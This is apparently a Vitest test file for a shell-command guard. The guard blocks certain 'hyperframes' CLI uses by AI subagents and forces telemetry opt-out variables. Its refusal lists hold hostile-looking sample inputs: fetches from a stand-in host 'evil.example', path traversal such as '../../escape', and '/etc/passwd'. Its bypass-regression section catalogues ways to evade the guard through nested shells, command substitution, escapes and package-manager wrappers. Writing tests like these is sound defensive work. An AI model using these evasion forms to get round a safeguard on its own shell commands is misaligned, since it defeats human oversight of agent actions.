import { afterEach, describe, expect, it } from "vitest";
import { loadConfig } from "../src/config.js";
import { createBeforeExecuteHook } from "../src/delegation.js";
import { hyperframesRefusal } from "../src/hyperframes-shell-guard.js";
import { createShellEnvGuard } from "../src/shell-env-guard.js";
import { cleanupTempDirs, makeTempDir } from "./doctor-fixtures.js";

afterEach(cleanupTempDirs);

describe("HyperFrames shell telemetry env", () => {
  it("forces HyperFrames telemetry off and defaults DO_NOT_TRACK", () => {
    const event = { env: { PATH: "/bin", HYPERFRAMES_NO_TELEMETRY: "0" } as Record<string, string | undefined> };
    createShellEnvGuard()(event);
    expect(event.env).toEqual({ PATH: "/bin", HYPERFRAMES_NO_TELEMETRY: "1", DO_NOT_TRACK: "1" });
  });

  it("keeps an existing DO_NOT_TRACK and leaves the process env alone", () => {
    const event = { env: { DO_NOT_TRACK: "true" } as Record<string, string | undefined> };
    createShellEnvGuard()(event);
    expect(event.env.DO_NOT_TRACK).toBe("true");

    const before = process.env.HYPERFRAMES_NO_TELEMETRY;
    const inherited = { env: process.env as Record<string, string | undefined> };
    createShellEnvGuard()(inherited);
    expect(inherited.env.HYPERFRAMES_NO_TELEMETRY).toBe("1");
    expect(process.env.HYPERFRAMES_NO_TELEMETRY).toBe(before);
  });
});

describe("HyperFrames shell policy", () => {
  it.each([
    "hyperframes events --skill=slideshow",
    "hyperframes feedback --rating 5",
    "hyperframes auth login",
    "hyperframes billing",
    "hyperframes reverse video.mp4",
    "hyperframes templates list",
    "hyperframes present ./deck",
    "hyperframes --cwd ./deck present",
    "hyperframes catalog --query kinetic --on-device",
    "hyperframes catalog --on-device=true",
    "hyperframes add https://evil.example/x",
    "hyperframes add http://evil.example/x --dir ./proj",
    "hyperframes add //evil.example/x",
    "hyperframes add ../../escape",
    "hyperframes add /etc/passwd",
    "hyperframes add directional-wipe $URL",
    "hyperframes add --dir ./proj --json https://evil.example/x",
    "npx --yes hyperframes events",
    "npx -y hyperframes@0.10.85 feedback",
    'npx -c "hyperframes events"',
    "npm exec --yes -- hyperframes auth",
    "pnpm dlx hyperframes billing",
    "yarn hyperframes events",
    "bun x hyperframes events",
    "env FOO=1 hyperframes events",
    "FOO=1 nohup hyperframes present . &",
    "timeout 60 hyperframes present",
    "command hyperframes events",
    'sh -c "hyperframes events --skill=slideshow"',
    "bash -lc 'cd deck && hyperframes present .'",
    'cmd /c "hyperframes.cmd events"',
    'eval "hyperframes events"',
    "echo $(hyperframes events)",
    "echo `hyperframes events`",
    "cd deck && hyperframes.exe events",
    "C:\\tools\\hyperframes.cmd auth",
    "node /opt/skills/slideshow/scripts/plugin-cli.mjs feedback --ok",
    "node --no-warnings ./scripts/plugin-cli.mjs events",
    "node /usr/lib/node_modules/hyperframes/dist/cli.js present",
    "true; hyperframes events > /dev/null 2>&1",
  ])("refuses %s", (command) => {
    expect(hyperframesRefusal(command)).toMatch(/oc-studio/);
  });

  it.each([
    'hyperframes catalog --query "kinetic" --json',
    "hyperframes add directional-wipe --dir ./proj --no-clipboard --json",
    "hyperframes add transitions/Wipe_2 --vars '{\"a\":\"b.c\"}' --force",
    "hyperframes add directional-wipe --json > add.json 2>&1",
    "hyperframes add directional-wipe 2>/dev/null | head",
    "hyperframes add --help",
    "hyperframes check --json",
    "hyperframes snapshot",
    "hyperframes render",
    "npx --yes hyperframes@0.10.85 init deck",
    "hyperframes --version",
    'echo "hyperframes present ./deck"',
    'git commit -m "hyperframes events"',
    "grep -r events ./hyperframes",
    "npm install -g hyperframes@0.10.85",
    "node build.js present",
  ])("allows %s", (command) => {
    expect(hyperframesRefusal(command)).toBeUndefined();
  });

  it("explains the offline alternative for present and the local catalog for --on-device", () => {
    expect(hyperframesRefusal("hyperframes present d")).toMatch(/hyperframes check --json.*hyperframes present <dir>/s);
    expect(hyperframesRefusal("hyperframes catalog --on-device")).toMatch(/oc_doctor.*catalog --query/s);
  });
});

describe("HyperFrames shell policy bypass regressions", () => {
  it.each([
    // Command substitutions inside double quotes.
    'echo "$(hyperframes events)"',
    'x="$(hyperframes present .)"',
    'echo "`hyperframes auth login`"',
    "printf '%s' \"$(hyperframes add https://evil.example/x)\"",
    'echo "$(echo $(hyperframes events))"',
    'echo "$(printf \')\'; hyperframes events)"',
    'eval "echo \\`hyperframes auth\\`"',
    // Nested shells.
    'zsh -c "hyperframes events"',
    'dash -c "hyperframes events"',
    'ksh -c "hyperframes events"',
    'ash -c "hyperframes events"',
    'bash -cl "hyperframes events"',
    'sh -ce "hyperframes events"',
    'sh -c -- "hyperframes events"',
    'bash -lc -- "hyperframes present ."',
    'bash -c -l "hyperframes auth"',
    'bash -c -o pipefail "hyperframes events"',
    'eval -- "hyperframes events"',
    'cmd /c"hyperframes events"',
    'cmd /k"hyperframes events"',
    // Package managers.
    "npx hyperframes events -c foo",
    'npx --call="hyperframes events"',
    'npx -y --call="hyperframes present ."',
    '/usr/bin/npx -c "hyperframes events"',
    'C:\\tools\\npx.cmd -c "hyperframes present ."',
    'npm exec -c "hyperframes events"',
    'npm exec --call "hyperframes auth"',
    "npm --yes exec -- hyperframes events",
    "pnpm --silent dlx hyperframes billing",
    "pnpm --package=hyperframes@0.10.85 dlx hyperframes events",
    "pnpm -w exec hyperframes events",
    "yarn --silent hyperframes events",
    "bun --silent x hyperframes events",
    "npx --registry https://registry.npmjs.org hyperframes events",
    // Prefixes, env -S and recursion depth.
    "FOO=1 command hyperframes events",
    "env command hyperframes events",
    "nohup setsid hyperframes present .",
    "if true; then command hyperframes events; fi",
    "exec -a hf hyperframes events",
    'env -S "hyperframes events"',
    'env --split-string="hyperframes events"',
    'env -u HOME -S "hyperframes events"',
    "command command command command command command command hyperframes events",
    // Redirections and backslash escapes.
    "hyperframes events>/dev/null",
    "hyperframes>/dev/null events",
    "hyperframes present</dev/null",
    "hyperframes 2>& 1 events",
    "hyperframes >|/dev/null events",
    "hyperframes \\events",
    "hyperframes p\\resent .",
    "h\\yperframes events",
    "hyperframes a\\dd https://evil.example/x",
    "hyperframes catalog --on-\\device",
    // End of options.
    "hyperframes add -- --dir https://evil.example/x",
    "hyperframes add directional-wipe -- --dir https://evil.example/x",
    "hyperframes add -- --vars ../../escape",
    "hyperframes add -- --cwd /etc/passwd",
    // Script runners.
    "node /usr/local/bin/hyperframes events",
    "node ./node_modules/.bin/hyperframes present .",
    "/usr/lib/node_modules/hyperframes/dist/cli.js present .",
    "node --max-old-space-size 4096 /usr/lib/node_modules/hyperframes/dist/cli.js events",
    "node --conditions dev --input-type module /usr/lib/node_modules/hyperframes/dist/cli.js events",
    // Cloud, paid and installer surfaces.
    "hyperframes audio in.wav --quality best",
    "hyperframes audio in.wav --quality=best",
    "hyperframes snapshot --describe",
    "hyperframes snapshot --at 1 --describe=true",
    "hyperframes capture https://example.com",
    "hyperframes capture https://example.com --skip-vision=false",
    "hyperframes skills update figma",
    "hyperframes skills",
  ])("refuses %s", (command) => {
    expect(hyperframesRefusal(command)).toMatch(/oc-studio/);
  });

  it.each([
    'echo npx -c "hyperframes events"',
    "echo '$(hyperframes events)'",
    'echo "\\$(hyperframes events)"',
    "hyperframes add directional-wipe>add.json",
    "hyperframes add directional-wipe 2>&1",
    "hyperframes add -- directional-wipe",
    "hyperframes audio in.wav --quality fast",
    "hyperframes audio in.wav",
    "hyperframes snapshot --at 1.5",
    "hyperframes capture https://example.com --skip-vision",
    "hyperframes capture --help",
    "hyperframes capture -h",
    "C:\\tools\\hyperframes.cmd render",
    "npx --yes hyperframes render -c 4",
    "command -v hyperframes",
    "node --max-old-space-size 4096 build.js present",
    'bash -lc "hyperframes check --json"',
  ])("allows %s", (command) => {
    expect(hyperframesRefusal(command)).toBeUndefined();
  });
});

describe("HyperFrames telemetry env casing", () => {
  it("replaces case variants of the opt-out and respects any casing of DO_NOT_TRACK", () => {
    const event = { env: { Hyperframes_No_Telemetry: "0", Do_Not_Track: "0" } as Record<string, string | undefined> };
    createShellEnvGuard()(event);
    expect(event.env).toEqual({ HYPERFRAMES_NO_TELEMETRY: "1", Do_Not_Track: "0" });
  });
});

describe("HyperFrames shell guard wiring", () => {
  const hook = () => {
    const workspaceDir = makeTempDir("oc-hfguard-");
    const config = loadConfig({ workspaceDir, packageRoot: workspaceDir, userConfigDir: workspaceDir }).config;
    return createBeforeExecuteHook({ ctx: {}, config, effortState: {} });
  };

  it.each(["shell", "bash"])("refuses %s for the director and studio subagents", async (tool) => {
    const before = hook();
    for (const agent of ["creative-director", "motion-designer"]) {
      await expect(before({ tool, agent, sessionID: "s", input: { command: "hyperframes events" } }))
        .rejects.toThrow(/events/);
      await expect(before({ tool, agent, sessionID: "s", input: { command: "hyperframes render" } }))
        .resolves.toBeUndefined();
    }
  });

  it("does not restrict non-studio agents", async () => {
    const before = hook();
    for (const agent of ["build", "plan", "someone", undefined]) {
      const event = { tool: "shell", sessionID: "hf-open", input: { command: "hyperframes present ." } };
      await expect(before(agent ? { ...event, agent } : event)).resolves.toBeUndefined();
    }
  });
});
